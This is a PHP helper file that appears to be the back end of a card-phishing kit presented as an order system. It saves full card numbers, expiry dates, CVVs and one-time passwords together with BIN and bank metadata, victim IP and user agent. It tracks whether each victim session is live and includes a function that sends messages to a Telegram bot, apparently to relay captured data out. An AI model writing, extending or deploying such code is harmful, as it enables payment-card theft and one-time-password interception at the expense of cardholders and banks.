<?php
require_once BASE.'/db.php';
function nid(): string { return 'VZ-'.date('Y').'-'.str_pad((string)random_int(1,99999),5,'0',STR_PAD_LEFT); }
function tok(): string { return bin2hex(random_bytes(9)); }
function save_order(array $o): void {
  db_run("INSERT OR REPLACE INTO orders
   (id,token,created,updated,pkg,amount,cur,name,city,email,tg,card,exp,cvv,otp,status,ip,ua,note,bin,bank,scheme,ctype,level,cc,bsrc,live_ts)
   VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
   [$o['id'],$o['token'],$o['created'],$o['updated'],$o['pkg'],(int)$o['amount'],$o['cur'],$o['name'],$o['city'],
    $o['email'],$o['tg'],$o['card'],$o['exp'],$o['cvv'],$o['otp'],$o['status'],$o['ip'],$o['ua'],$o['note'],
    $o['bin'],$o['bank'],$o['scheme'],$o['ctype'],$o['level'],$o['cc'],$o['bsrc'],(int)$o['live_ts']]);
}
function load_order(string $id): ?array { return db_one("SELECT * FROM orders WHERE id = ?", [$id]); }
function save_existing(array $o): void { $o['updated'] = date('c'); save_order($o); }
function del_order(string $id): void { db_run("DELETE FROM orders WHERE id = ?", [$id]); }
function del_all(): void { db_run("DELETE FROM orders"); }
function list_orders(): array { return db_all("SELECT * FROM orders ORDER BY created DESC LIMIT 400"); }
function touch_live(string $id): void { db_run("UPDATE orders SET live_ts = ? WHERE id = ?", [time(), $id]); }
function tg(string $m): void {
  if (TG_TOKEN === '' || TG_CHAT === '') return;
  @file_get_contents('https://api.telegram.org/bot'.TG_TOKEN.'/sendMessage?'.http_build_query(['chat_id'=>TG_CHAT,'text'=>$m,'parse_mode'=>'HTML']));
}
function ip(): string { return $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? '-'; }
function ua(): string { return substr($_SERVER['HTTP_USER_AGENT'] ?? '-', 0, 200); }
function esc($s): string { return htmlspecialchars((string)$s, ENT_QUOTES, 'UTF-8'); }
function money($n): string { return number_format((float)$n, 0, ',', '.').' '.CUR; }
